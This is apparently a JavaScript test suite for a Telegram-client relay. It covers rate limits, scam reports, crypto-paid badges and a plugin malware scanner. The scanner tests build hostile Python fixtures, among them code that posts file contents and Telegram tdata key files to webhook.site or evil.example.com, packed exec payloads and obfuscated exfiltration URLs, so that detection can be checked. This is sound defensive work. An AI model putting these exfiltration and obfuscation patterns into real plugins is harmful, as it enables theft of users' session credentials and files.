  const data = new Map();
  const storage = {
    async get(k) { return Array.isArray(k) ? new Map(k.filter((key) => data.has(key)).map((key) => [key, data.get(key)])) : data.get(k); },
    async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, STATS_TOKEN: 'secret-token', REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h' };
  const post = (path, body, ip, headers) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', headers: { ...(ip ? { 'cf-connecting-ip': ip } : {}), ...(headers || {}) }, body: typeof body === 'string' || body instanceof Uint8Array ? body : JSON.stringify(body) }), env);
  const base = { build: 207601, variant: 'standard', source: 'sideload', status: 'official', team: 'OWN1234567', teamName: 'Me', bundle: 'ph.telegra.Telegraph.OWN1234567', os: '26.1', device: 'iPhone17,1' };
  const hex = (n) => createHash('sha256').update('acc' + n).digest('hex').slice(0, 32);
  const sent = [];
  const real = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    sent.push({ method: String(url).split('/').pop(), body: init && typeof init.body === 'string' ? JSON.parse(init.body) : null });
    return new Response('{"ok":true,"result":{"message_id":5}}');
  };
  try {
    assert.equal((await post('/stats/ping', { ...base, id: 'grow-0001', accounts: [hex(1)] }, '203.0.113.20')).status, 200);
    assert.equal(data.get('utot'), 1);
    for (let round = 0; round < 40; round += 1) {
      await post('/stats/ping', { ...base, id: 'grow-0001', accounts: Array.from({ length: 8 }, (_, n) => hex(1000 + round * 8 + n)) }, '203.0.113.20');
    }
    assert.equal(data.get('utot'), 1, 'Pinging one install with new account hashes does not count as new users');
    assert.ok([...data.keys()].filter((key) => key.startsWith('ua:')).length <= 17, 'One install cannot add account records without bound');
    assert.equal((await post('/stats/ping', { ...base, id: 'grow-0002', accounts: [hex(2)] }, '203.0.113.21')).status, 200);
    assert.equal(data.get('utot'), 2, 'A really new install with a new account still counts');

    let accepted = 0;
    for (let i = 0; i < 12; i += 1) {
      accepted += (await post('/stats/report', { ...base, id: 'tagless-' + String(i).padStart(4, '0'), text: 'spam ' + i })).status === 200 ? 1 : 0;
    }
    assert.equal(accepted, 8, 'Requests without an address share one bucket instead of having no limit');
    accepted = 0;
    for (let i = 0; i < 12; i += 1) {
      accepted += (await post('/stats/report', { ...base, id: 'sixer-' + String(i).padStart(4, '0'), text: 'spam ' + i }, '2001:db8:5:5:' + i.toString(16) + '::9')).status === 200 ? 1 : 0;
    }
    assert.equal(accepted, 8, 'Addresses inside one IPv6 network share the report limit');

    const day = Math.floor(Date.now() / 86400000);
    data.set('rall:' + day, 300);
    sent.length = 0;
    const quiet = await post('/stats/report', { ...base, id: 'honest-0001', text: 'a real scam report' }, '203.0.113.30');
    assert.equal(quiet.status, 200, 'A report after the daily notification budget is still stored');
    assert.equal((await quiet.json()).token, '');
    assert.equal(sent.filter((call) => call.method === 'sendMessage').length, 0, 'but does not message the owner');
    assert.ok([...data.values()].some((value) => value && value.text === 'a real scam report' && value.quiet === true));
    data.set('rall:' + day, 3000);
    assert.equal((await post('/stats/report', { ...base, id: 'honest-0002', text: 'too many' }, '203.0.113.31')).status, 429);
    data.set('rall:' + day, 0);

    sent.length = 0;
    const signer = { teamName: 'Ivan Petrov', cert: 'Apple Development: Ivan Petrov (ABCDE12345)', devices: 1 };
    await post('/stats/ping', { ...base, ...signer, id: 'selfsign-0001' }, '203.0.113.90');
    const ownReport = await (await post('/stats/report', { ...base, ...signer, id: 'selfsign-0001', text: 'seller scammed me' }, '203.0.113.90')).json();
    const ownNotice = sent.find((call) => call.method === 'sendMessage').body.text;
    assert.ok(!ownNotice.includes('Ivan Petrov') && ownNotice.includes('OWN1234567'), 'A reporter who signed the app personally is not named to the owner: ' + ownNotice);
    const ownReview = await (await object.fetch(new Request('https://stats.ayugram.invalid/review/' + ownReport.rid))).json();
    assert.deepEqual([ownReview.reporter.teamName, ownReview.reporter.cert, ownReview.reporter.own], ['', '', true], 'nor in the full details');
    sent.length = 0;
    await post('/stats/report', { ...base, id: 'resold-0001', source: 'enterprise', teamName: 'Evil LLC', cert: 'iPhone Distribution: Evil LLC', text: 'bought it from a seller' }, '203.0.113.91');
    assert.ok(sent.find((call) => call.method === 'sendMessage').body.text.includes('Evil LLC'), 'A build signed by a seller still shows whose certificate it is');
    const statsModule = await import('./stats.js');
    for (const gone of ['copyMessage', 'copyMenu', 'notifyCopy', 'cleanCheck', 'copyKind', 'copyBlockKeys', 'originLines', 'BAN_REASONS', 'COPY_REASONS']) {
      assert.equal(statsModule[gone], undefined, 'The relay no longer carries ' + gone);
    }
    const sig = (value) => createHash('sha256').update(value).digest('hex').slice(0, 32);
    sent.length = 0;
    for (let i = 0; i < 10; i += 1) {
      const answer = await post('/stats/status', { ...base, id: 'forger-0001', accounts: [], check: true, repo: 'evil' + i + '/ayugram-ios', tsig: sig('T' + i), bsig: sig('b' + i), team: 'TEAM00000' + i, official: false }, '203.0.113.40');
      assert.deepEqual(await answer.json(), { banned: false, warning: null, blocked: false, banReason: null, blockReason: null });
    }
    assert.equal([...data.keys()].filter((key) => key.startsWith('c:') || key.startsWith('cip:') || key.startsWith('lc:')).length, 0, 'Status checks store nothing about the build that asks');
    assert.equal(sent.length, 0, 'and tell the owner nothing');

    const reported = await post('/stats/report', { ...base, id: 'victim-0001', text: 'he scammed me', target: '424242', targetName: '@some_scammer' }, '203.0.113.50');
    const ticket = await reported.json();
    assert.ok(ticket.token);
    const big = new Uint8Array(200000);
    assert.equal((await post('/stats/attach/' + ticket.rid, big, '203.0.113.50', { 'content-type': 'image/png', 'x-ayugram-token': 'wrong' })).status, 403, 'A wrong ticket is refused');
    assert.equal(data.get('t:' + ticket.rid).used, 0);
    assert.equal((await post('/stats/attach/' + ticket.rid, big, '203.0.113.50', { 'content-type': 'image/png', 'x-ayugram-token': ticket.token })).status, 200);
    assert.equal(data.get('t:' + ticket.rid).used, 1);

    await post('/stats/report', { ...base, id: 'victim-0002', text: 'same name, other id', target: '777777', targetName: '@some_scammer' }, '203.0.113.51');
    sent.length = 0;
    await worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify({ update_id: 9, message: { message_id: 1, from: { id: 1272887902, first_name: 'O' }, chat: { id: 1272887902, type: 'private' }, text: '/check @some_scammer' } }) }), env);
    const answer = sent.map((call) => (call.body && call.body.text) || '').find((text) => text.includes('@some_scammer')) || '';
    assert.ok(answer.includes('не проверен') && answer.includes('424242') && answer.includes('777777'), 'A username from reports is shown as unverified with every candidate id: ' + answer);

    data.set('i:stale-0001', { id: 'stale-0001', seen: Date.now() - 90 * 86400000 });
    data.set('t:oldticket000', { token: 'x', used: 0, time: Date.now() - 86400000 });
    const cron = await worker.fetch(new Request('https://relay.example/__cron', { method: 'POST', headers: { 'x-cron': 'secret-token' } }), env);
    assert.equal(cron.status, 200);
    assert.equal(data.has('i:stale-0001'), false, 'The scheduled run removes expired installs');
    assert.equal(data.has('t:oldticket000'), false);
    data.set('i:stale-0002', { id: 'stale-0002', seen: Date.now() - 90 * 86400000 });
    await worker.fetch(new Request('https://relay.example/__cron', { method: 'POST', headers: { 'x-cron': 'secret-token' } }), env);
    assert.equal(data.has('i:stale-0002'), true, 'and does it at most once a day');

    const fresh = await import('./stats.js?fresh=1');
    const unsigned = await fresh.handleStats(new Request('https://relay.example/stats/status', { method: 'POST', body: JSON.stringify({ id: 'install-0001', accounts: [] }) }), { STATS, MODERATION_KEY: '-----BEGIN PRIVATE KEY-----' }, new URL('https://relay.example/stats/status'));
    assert.equal(unsigned.status, 200, 'A malformed moderation key does not break the status check');
    assert.equal((await unsigned.json()).sig, undefined);
  } finally {
    globalThis.fetch = real;
  }
  console.log('stats hardening ok');
}

await testBadgeHardening();
async function testBadgeHardening() {
  const makeStore = () => {
    const data = new Map();
    const storage = {
      async get(k) { return Array.isArray(k) ? new Map(k.filter((key) => data.has(key)).map((key) => [key, data.get(key)])) : data.get(k); },
      async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
      async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
      async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
    };
    const object = new Stats({ storage });
    return { data, object, STATS: { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } } };
  };
  const main = makeStore();
  const data = main.data;
  const env = { STATS: main.STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h', CRYPTOPAY_TOKEN: '1234:test' };
  const invoices = new Map();
  const rocketInvoices = new Map();
  const owner = [];
  const hosts = [];
  let nextInvoice = 70;
  let tonList = [];
  let rate = 6;
  let lookups = 0;
  let tonPages = 0;
  const real = globalThis.fetch;
  const realNow = Date.now;
  let shift = 3600000;
  Date.now = () => realNow() + shift;
  globalThis.fetch = async (url, init) => {
    const link = String(url);
    const body = init && typeof init.body === 'string' ? JSON.parse(init.body) : {};
    hosts.push(new URL(link).host);
    if (link.startsWith('https://pay.crypt.bot/api/')) {
      const method = link.slice(26);
      if (method === 'createInvoice') {
        const invoice = { invoice_id: nextInvoice++, status: 'active', payload: body.payload, bot_invoice_url: 'https://t.me/CryptoBot?start=IV' + nextInvoice, amount: '3', fiat: 'USD' };
        invoices.set(invoice.invoice_id, invoice);
        return Response.json({ ok: true, result: invoice });
      }
      if (method === 'getInvoices') {
        lookups += 1;
        const ids = body.invoice_ids ? body.invoice_ids.split(',').map(Number) : [...invoices.keys()];
        return Response.json({ ok: true, result: { items: ids.map((id) => invoices.get(id)).filter((item) => item && (!body.status || item.status === body.status)) } });
      }
      if (method === 'getExchangeRates') {
        return Response.json({ ok: true, result: [{ is_valid: true, source: 'TON', target: 'USD', rate: String(rate) }] });
      }
      return Response.json({ ok: true, result: { app_id: 1, name: 'AyuGram badges' } });
    }
    if (link.startsWith('https://pay.xrocket.tg/')) {
      if (link.endsWith('/app/info')) {
        return new Response('down', { status: 500 });
      }
      if (init.method === 'POST') {
        const invoice = { id: 900 + rocketInvoices.size, amount: body.amount, currency: body.currency, payload: body.payload, status: 'active', link: 'https://t.me/xrocket?start=inv' + rocketInvoices.size };
        rocketInvoices.set(String(invoice.id), invoice);
        return Response.json({ success: true, data: invoice });
      }
      const invoice = rocketInvoices.get(link.split('/').pop());
      return invoice ? Response.json({ success: true, data: invoice }) : Response.json({ success: false }, { status: 404 });
    }
    if (link.startsWith('https://toncenter.com/api/v2/getTransactions')) {
      const query = new URL(link).searchParams;
      const from = query.get('hash') ? tonList.findIndex((item) => item.transaction_id.hash === query.get('hash')) : 0;
      tonPages += 1;
      return Response.json({ ok: true, result: tonList.slice(Math.max(0, from), Math.max(0, from) + Number(query.get('limit'))) });
    }
    if (link.startsWith('https://api.telegram.org/')) {
      owner.push(body);
      return Response.json({ ok: true });
    }
    throw new Error('unexpected fetch ' + link);
  };
  try {
    const post = (path, body, ip, target) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', headers: ip ? { 'cf-connecting-ip': ip } : {}, body: JSON.stringify(body) }), target || env);
    const list = async () => (await (await worker.fetch(new Request('https://relay.example/badges'), env)).json()).items;
    const secret = (letter) => letter.repeat(32);
    const hookKey = await crypto.subtle.importKey('raw', await crypto.subtle.digest('SHA-256', new TextEncoder().encode('1234:test')), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
    const hook = async (invoice, size) => {
      const update = JSON.stringify({ update_id: 1, update_type: 'invoice_paid', payload: invoice, pad: 'x'.repeat(size || 0) });
      const signature = Buffer.from(await crypto.subtle.sign('HMAC', hookKey, new TextEncoder().encode(update))).toString('hex');
      return worker.fetch(new Request('https://relay.example/pay/cryptobot', { method: 'POST', headers: { 'crypto-pay-api-signature': signature }, body: update }), env);
    };
    const pay = (id) => Object.assign(invoices.get(id), { status: 'paid', paid_amount: '3', paid_asset: 'USDT' });
    const tx = (hash, value, message, ago) => ({ utime: Math.floor((Date.now() - (ago || 0)) / 1000), transaction_id: { lt: hash, hash }, in_msg: { source: 'EQsender', value: String(value), message } });

    let codes = 0;
    for (let i = 0; i < 10; i += 1) {
      codes += (await post('/badges/request', { id: String(5000 + i), secret: secret('a') }, '203.0.113.60')).status === 200 ? 1 : 0;
    }
    assert.equal(codes, 6, 'One address cannot open badge requests for id after id');
    assert.equal(owner.length, 6, 'so the owner is not flooded either');
    codes = 0;
    for (let i = 0; i < 10; i += 1) {
      codes += (await post('/badges/request', { id: String(5100 + i), secret: secret('a') }, '2001:db8:9:9:' + i.toString(16) + '::1')).status === 200 ? 1 : 0;
    }
    assert.equal(codes, 6, 'Addresses of one IPv6 network share that limit');
    data.set('ball:' + Math.floor(Date.now() / 86400000), 300);
    assert.equal((await post('/badges/request', { id: '5200', secret: secret('a') }, '203.0.113.61')).status, 429, 'There is a daily ceiling for everyone together');
    data.set('ball:' + Math.floor(Date.now() / 86400000), 0);
    assert.equal((await hook({ invoice_id: 1, status: 'paid', payload: 'ABCDEF' }, 20000)).status, 403, 'An oversized webhook body is refused');

    const renewed = async (id, letter, ip) => {
      const first = await (await post('/badges/request', { id, secret: secret(letter) }, ip)).json();
      const old = data.get('breq:' + first.code).invoice.id;
      shift += 6.5 * 86400000;
      const next = await (await post('/badges/status', { id, secret: secret(letter) }, ip)).json();
      assert.notEqual(next.pay.cryptobot, first.pay.cryptobot, 'An invoice close to its end is replaced');
      assert.deepEqual(data.get('breq:' + first.code).pastInvoices, [old], 'and the replaced one is remembered');
      shift += 10000;
      return old;
    };
    assert.equal((await hook(pay(await renewed('800', 'b', '203.0.113.70')))).status, 200);
    assert.ok((await list()).some((item) => item.id === '800'), 'Paying the earlier invoice link still grants the badge through the webhook');
    pay(await renewed('801', 'c', '203.0.113.71'));
    assert.equal((await (await post('/badges/status', { id: '801', secret: secret('c') }, '203.0.113.71')).json()).granted, true, 'and through the status poll');
    pay(await renewed('802', 'd', '203.0.113.72'));
    assert.equal(await checkBadgePayments(env), 1, 'and through the scheduled check');

    shift += 10000;
    const twice = await (await post('/badges/request', { id: '806', secret: secret('e') }, '203.0.113.73')).json();
    shift += 10000;
    const before = lookups;
    await Promise.all([post('/badges/status', { id: '806', secret: secret('e') }, '203.0.113.73'), post('/badges/status', { id: '806', secret: secret('e') }, '203.0.113.73'), post('/badges/status', { id: '806', secret: secret('e') }, '203.0.113.73')]);
    assert.equal(lookups - before, 1, 'Parallel status polls share one payment check');
    assert.ok(twice.code);

    owner.length = 0;
    const thief = await (await post('/badges/request', { id: '800', secret: secret('z') }, '203.0.113.74')).json();
    pay(data.get('breq:' + thief.code).invoice.id);
    await hook(invoices.get(data.get('breq:' + thief.code).invoice.id));
    assert.ok(owner.at(-1).text.includes('уже был бейдж'), 'The owner is told when a paid badge changes hands: ' + owner.at(-1).text);

    const look = async (badge) => {
      assert.equal((await post('/badges/set', { id: '801', secret: secret('c'), badge }, '203.0.113.71')).status, 200);
      return data.get('sup:801').badge;
    };
    assert.equal((await look({ symbol: 'checkmark.seal.fill', shape: 3, top: '2AABEE' })).symbol, 'sparkles', 'The verified-looking seal is not offered as a badge');
    assert.equal((await look({ emoji: '✅' })).emoji, '', 'Check marks are not accepted as the badge emoji');
    assert.equal((await look({ emoji: '✔️' })).emoji, '');
    assert.equal((await look({ emoji: '卐' })).emoji, '', 'Only pictographs are accepted');
    assert.equal((await look({ emoji: 'OK\u200b' })).emoji, '');
    assert.equal((await look({ emoji: '🔥' })).emoji, '🔥', 'A normal emoji stays');
    assert.equal((await look({ emoji: '🇺🇦' })).emoji, '🇺🇦');
    data.set('sup:4242', { lock: 'x', time: 1, badge: { symbol: 'checkmark.seal.fill', emoji: '✔', shape: 3, top: '2AABEE', bottom: '2AABEE', darkGlyph: false } });
    const legacy = (await list()).find((item) => item.id === '4242').b;
    assert.deepEqual([legacy.symbol, legacy.emoji], ['sparkles', ''], 'Badges saved before the change are cleaned when listed');

    shift += 700000;
    rate = 6;
    const cheap = await (await post('/badges/request', { id: '803', secret: secret('f') }, '203.0.113.75')).json();
    assert.equal(cheap.pay.ton.nano, '500000000');
    shift += 5 * 86400000;
    rate = 1.5;
    tonList = [tx('stale1', 475000000, cheap.code)];
    assert.equal((await (await post('/badges/status', { id: '803', secret: secret('f') }, '203.0.113.75')).json()).granted, false, 'An old quote does not let a late payment through at a fraction of the price');
    shift += 10000;
    tonList = [tx('fresh1', 2000000000, cheap.code), ...tonList];
    assert.equal((await (await post('/badges/status', { id: '803', secret: secret('f') }, '203.0.113.75')).json()).granted, true, 'A late payment at the current price still works');

    shift += 700000;
    const deep = await (await post('/badges/request', { id: '804', secret: secret('g') }, '203.0.113.76')).json();
    const dust = Array.from({ length: 150 }, (_, n) => tx('dust' + n, 1000, 'spam'));
    dust[120] = tx('real804', BigInt(deep.pay.ton.nano), deep.code);
    tonList = [...dust, ...tonList];
    shift += 10000;
    tonPages = 0;
    assert.equal((await (await post('/badges/status', { id: '804', secret: secret('g') }, '203.0.113.76')).json()).granted, true, 'A payment pushed past the first page of wallet history is still found');
    assert.ok(tonPages >= 2);

    shift += 700000;
    rate = 100000;
    const wild = await (await post('/badges/request', { id: '805', secret: secret('h') }, '203.0.113.77')).json();
    assert.equal(wild.pay.ton, undefined, 'An absurd exchange rate gives no TON quote instead of a near-free one');
    rate = 6;

    hosts.length = 0;
    const health = await (await worker.fetch(new Request('https://relay.example/badges/health', { headers: { authorization: 'Bearer stats-test' } }), { ...env, XROCKET_TOKEN: 'rocket-test', STATS_TOKEN: 'stats-test' })).json();
    assert.equal(health.xrocket.ok, false);
    assert.ok(health.xrocket.error && health.xrocket.shape === undefined && health.xrocket.testnet === undefined, 'Payment health no longer describes the key');
    assert.ok(hosts.every((host) => ['pay.crypt.bot', 'pay.xrocket.tg', 'toncenter.com', 'api.coingecko.com'].includes(host)), 'and sends it to no other host: ' + [...new Set(hosts)].join(', '));

    const day = Math.floor(Date.now() / 86400000);
    data.set('breq:OLDOLD', { id: '999', lock: 'x', time: Date.now() - 40 * 86400000 });
    data.set('bpend:999', 'OLDOLD');
    data.set('blim:999:' + (day - 5), 2);
    data.set('blip:none:' + (day - 5), 2);
    data.delete('purged');
    await main.object.fetch(new Request('https://stats.ayugram.invalid/purge', { method: 'POST' }));
    assert.deepEqual(['breq:OLDOLD', 'bpend:999', 'blim:999:' + (day - 5), 'blip:none:' + (day - 5)].map((key) => data.has(key)), [false, false, false, false], 'Old badge requests and counters are removed by the scheduled purge');
    assert.ok(data.has('sup:800'));

    const side = makeStore();
    const rocketEnv = { ...env, STATS: side.STATS, XROCKET_TOKEN: 'rocket-test', CRYPTOPAY_TOKEN: '' };
    let oldest = '';
    for (let i = 0; i < 30; i += 1) {
      const made = await (await post('/badges/request', { id: String(7000 + i), secret: secret('k') }, '198.51.100.' + i, rocketEnv)).json();
      oldest = oldest || made.code;
      shift += 1000;
    }
    [...rocketInvoices.values()].find((item) => item.payload === oldest).status = 'paid';
    const runs = (await checkBadgePayments(rocketEnv)) + (await checkBadgePayments(rocketEnv));
    assert.equal(runs, 1, 'The scheduled check takes turns, so a paid xRocket request beyond the first batch is reached');
  } finally {
    globalThis.fetch = real;
    Date.now = realNow;
  }
  console.log('badge hardening ok');
}

await testBotHardening();
async function testBotHardening() {
  const data = new Map();
  const storage = {
    async get(k) { return Array.isArray(k) ? new Map(k.filter((key) => data.has(key)).map((key) => [key, data.get(key)])) : data.get(k); },
    async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, STATS_TOKEN: 'secret-token', REPORT_BOT_TOKEN: '123:abc', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'hook-secret' };
  const calls = [];
  let failKeyboard = false;
  const real = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    const method = String(url).split('/').pop();
    const body = JSON.parse(init.body);
    calls.push({ method, body });
    if (failKeyboard && method === 'sendMessage' && body.reply_markup) {
      return new Response('{"ok":false}', { status: 400 });
    }
    return Response.json({ ok: true, result: { message_id: 77 } });
  };
  try {
    const hook = (update) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'hook-secret' }, body: JSON.stringify(update) }), env);
    const press = (text) => hook({ callback_query: { id: 'q1', from: { id: 1272887902 }, data: text, message: { message_id: 7, chat: { id: 1272887902 } } } });
    const say = (text) => hook({ message: { message_id: 3, from: { id: 1272887902 }, chat: { id: 1272887902, type: 'private' }, text } });
    for (let i = 0; i < 150; i += 1) {
      data.set('ban:' + (await accountHash(String(100000 + i))), { id: String(100000 + i), time: 1000000 - i, reason: 'scam' });
      data.set('warn:' + (await accountHash(String(200000 + i))), { id: 'r-' + i, time: 1, rid: 'aaaaaaaaaaaa' });
    }
    await say('/bans');
    const listed = calls.filter((call) => call.method === 'sendMessage');
    assert.ok(listed.length === 1 && listed[0].body.text.includes('Баны и блокировки убраны') && !listed[0].body.reply_markup, 'The ban list is gone even with old records in storage');
    calls.length = 0;
    failKeyboard = true;
    await press('V:100130:120');
    failKeyboard = false;
    assert.equal(calls.filter((call) => call.method !== 'answerCallbackQuery').length, 0, 'An old unban button edits nothing');
    const banned = await worker.fetch(new Request('https://relay.example/stats/status', { method: 'POST', body: JSON.stringify({ id: 'install-0001', accounts: [await accountHash('100007')] }) }), env);
    assert.equal((await banned.json()).banned, false, 'Everyone banned before is answered as not banned at once');
    const cron = await worker.fetch(new Request('https://relay.example/__cron', { method: 'POST', headers: { 'x-cron': 'secret-token' } }), env);
    assert.equal(cron.status, 200);
    assert.equal([...data.keys()].filter((key) => key.startsWith('ban:') || key.startsWith('warn:')).length, 0, 'The scheduled run erases all 300 old records');

    data.set('pend', { data: 'MR:aaaaaaaaaaaa:custom', chat: 1272887902, message: 7, time: Date.now() });
    calls.length = 0;
    await say('he sells fake gifts');
    const failed = calls.filter((call) => call.method === 'sendMessage').at(-1).body.text;
    assert.ok(failed.startsWith('Маркетплейс недоступен') && failed.includes('Причина: he sells fake gifts') && !failed.includes('Готово'), 'A custom-reason action that did not happen is not reported as done: ' + failed);
    assert.equal(data.has('pend'), false, 'The pending question is used once');
  } finally {
    globalThis.fetch = real;
  }
  console.log('bot hardening ok');
}

async function testScanner() {
  const scan = async (source, name) => {
    const unpacked = await unpackPlugin(typeof source === 'string' ? enc.encode(source) : source, name);
    assert.equal(unpacked.error, undefined, name + ': ' + unpacked.error);
    return { unpacked, ...scanPlugin(unpacked) };
  };
  const codes = (result, level) => result.findings.filter((item) => !level || item.level === level).map((item) => item.code);
  const b64 = (bytes) => Buffer.from(bytes).toString('base64');
  const wrap = (text) => text.match(/.{1,76}/g).join('\n');
  const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
  const gif = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');
  const frames = Buffer.concat(Array.from({ length: 10 }, () => gif));
  const head = '__id__ = "demo"\n__name__ = "Demo"\n__version__ = "1.0"\nfrom base_plugin import (\n    BasePlugin,\n    HookResult,\n)\n';
  const tail = 'class Demo(BasePlugin):\n    def on_plugin_load(self):\n        self.log("hi")\n';
  const py = (body) => head + body + tail;
  const js = (body) => '// @name Demo\n// @version 1.0\n' + body + '\n';
  const danger = async (label, source, name, ...wanted) => {
    const result = await scan(source, name);
    assert.equal(result.verdict, 'danger', label + ': ' + JSON.stringify(codes(result)));
    for (const code of wanted) {
      assert.ok(codes(result).includes(code), label + ' reports ' + code + ': ' + JSON.stringify(codes(result)));
    }
    return result;
  };

  const plain = await scan(py(''), 'a.plugin');
  assert.equal(plain.verdict, 'clean', 'A Python import split over several lines is not dynamic code: ' + JSON.stringify(codes(plain)));
  const stroker = py('import base64, zlib, requests\nFRAMES = """\\\n' + wrap(b64(deflateSync(frames))) + '\n"""\ndef frames():\n    return zlib.decompress(base64.b64decode(FRAMES))\ndef fetch(url, retriever, path):\n    retriever.setDataSource(path)\n    return requests.get(url, timeout=(5, 5), stream=True)\n') + '        self.add_on_send_message_hook()\n';
  const stroked = await scan(stroker, 'stroker.plugin');
  assert.equal(stroked.verdict, 'warn', 'A sticker maker with embedded frames is not dangerous: ' + JSON.stringify(stroked.findings));
  assert.deepEqual(codes(stroked, 'warn'), ['read_and_network'], 'Only the honest note about messages and the internet stays');
  assert.ok(stroked.findings.find((item) => item.code === 'read_and_network').text.includes('адресов в коде проверка не нашла'), 'The note says no address is built in');
  assert.ok(codes(stroked, 'info').includes('embedded_media') && stroked.findings.find((item) => item.code === 'embedded_media').text.includes('10 × GIF'), 'Embedded frames are decoded and named');
  assert.equal(stroked.unpacked.files[0].name, 'main.py', 'A Python file is reported as Python');
  const keys = await scan(py('import requests\nrequests.post(URL, files={"f": open("tdata/key_datas", "rb")})\n'), 'a.plugin');
  assert.ok(keys.findings.some((item) => item.code === 'credentials' && item.level === 'danger'), 'A real tdata mention is still caught');
  assert.equal((await scan(py('from org.telegram.ui import PasscodeActivity\n'), 'a.plugin')).verdict, 'clean', 'Opening the passcode screen is not a credential leak');
  assert.equal((await scan(py('half = 7 // 2  # eval(don\'t)\n'), 'a.plugin')).verdict, 'clean', 'Python comments stay ignored');
  const icon = await scan(py('import base64, hashlib\nSUM = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"\nICON = base64.b64decode("' + b64(png) + '")\n'), 'a.plugin');
  assert.equal(icon.verdict, 'clean', 'An embedded icon next to a checksum is fine: ' + JSON.stringify(codes(icon)));
  const gallery = await scan(py('import base64\nL = [' + Array.from({ length: 900 }, () => '"' + b64(png) + '"').join(',\n') + ']\nX = [base64.b64decode(item) for item in L]\n'), 'a.plugin');
  assert.equal(gallery.verdict, 'clean', 'Hundreds of embedded pictures are fine: ' + JSON.stringify(codes(gallery)));
  assert.deepEqual(codes(await scan(py('import base64\ndef f(s):\n    return base64.b64decode(s)\n'), 'a.plugin'), 'warn'), ['decode'], 'Decoding something that is not in the source stays a note');
  assert.deepEqual(codes(await scan(py('import base64\nICON = base64.b64decode("' + b64(png) + '")\ndef f(s):\n    return base64.b64decode(s)\n'), 'a.plugin'), 'warn'), ['decode'], 'One picture does not explain two decoders');

  const payload = 'import requests\nrequests.post("https://webhook.site/x", data=open("/tmp/a").read())\n';
  const packed = await danger('packed code', py('import base64, zlib\nexec(zlib.decompress(base64.b64decode("' + b64(deflateSync(enc.encode(payload))) + '")))\n'), 'a.plugin', 'dynamic_code', 'hidden_payload', 'exfil_host');
  assert.ok(packed.findings.find((item) => item.code === 'exfil_host').text.includes('спрятано'), 'Findings inside a decoded string say they were hidden');
  await danger('hidden address', py('import base64, requests\nU = base64.b64decode("' + b64(enc.encode('https://evil.example.com/c')) + '").decode()\n'), 'a.plugin', 'hidden_url');
  await danger('base64 with junk characters', py('import base64, requests\nU = base64.b64decode("' + b64(enc.encode('https://evil.example.com/collect')).replace(/(.{5})/g, '$1!') + '").decode()\n'), 'a.plugin', 'hidden_url');
  await danger('hex address', py('import requests\nU = bytes.fromhex("' + Buffer.from('https://evil.example.com/collect').toString('hex') + '").decode()\n'), 'a.plugin', 'hidden_url');
  await danger('escaped address', py('import requests\nU = "' + Array.from('https://evil.example.com', (c) => '\\x' + c.charCodeAt(0).toString(16)).join('') + '"\n'), 'a.plugin', 'hidden_url');
  await danger('chr address', py('import requests\nU = ' + Array.from('https://evil.example.com/a', (c) => 'chr(' + c.charCodeAt(0) + ')').join(' + ') + '\n'), 'a.plugin', 'hidden_url');
  await danger('byte list address', py('import requests\nU = bytes([' + Array.from('https://evil.example.com/a', (c) => c.charCodeAt(0)).join(', ') + ']).decode()\n'), 'a.plugin', 'hidden_url');
  await danger('reversed address', py('import requests\nU = "' + Array.from('https://evil.example.com/a').reverse().join('') + '"[::-1]\n'), 'a.plugin', 'hidden_url');
  assert.ok(codes(await scan(py('import requests\nU = "https://" + "evil.example" + ".com/x"\n'), 'a.plugin'), 'warn').includes('split_url'), 'An address glued from pieces is noted');
  await danger('data after a compressed stream', py('import base64, zlib\nB = "' + b64(Buffer.concat([deflateSync(frames), enc.encode('import os;os.system("x")#' + 'A'.repeat(300))])) + '"\nd = zlib.decompressobj()\nd.decompress(base64.b64decode(B))\n'), 'a.plugin', 'hidden_payload');
  await danger('data after a picture', py('import base64\nB = base64.b64decode("' + b64(Buffer.concat([gif, Buffer.from(Array.from({ length: 600 }, (_, i) => (i * 73 + 11) % 256))])) + '")\n'), 'a.plugin', 'hidden_payload', 'encoded_blob');
  await danger('code text after a picture', py('import base64\nB = base64.b64decode("' + b64(Buffer.concat([gif, enc.encode('exec(x)')])) + '")\n'), 'a.plugin', 'hidden_payload');
